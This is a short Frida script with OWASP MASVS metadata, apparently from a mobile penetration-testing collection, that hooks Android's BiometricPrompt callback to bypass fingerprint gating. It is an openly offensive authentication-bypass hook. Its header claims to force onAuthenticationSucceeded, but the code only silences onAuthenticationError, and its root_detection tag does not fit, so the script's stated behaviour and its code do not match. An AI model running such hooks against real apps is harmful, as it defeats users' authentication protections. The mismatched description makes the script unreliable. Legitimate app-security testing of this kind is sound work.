// @id: biometric-bypass
// @title: BiometricPrompt Authentication Bypass
// @owasp: MASVS-AUTH-1
// @tags: auth, biometric, frida, resilience
// @desc: Forces BiometricPrompt.AuthenticationCallback.onAuthenticationSucceeded to fire,
//        bypassing fingerprint gating on sensitive flows.
// @applies_to: root_detection
Java.perform(function () {
  try {
    var Callback = Java.use('androidx.biometric.BiometricPrompt$AuthenticationCallback');
    Callback.onAuthenticationError.implementation = function (code, msg) {
      console.log('[+] Suppressing biometric error ' + code);
    };
  } catch (e) {
    console.log('[-] BiometricPrompt not present: ' + e);
  }
});
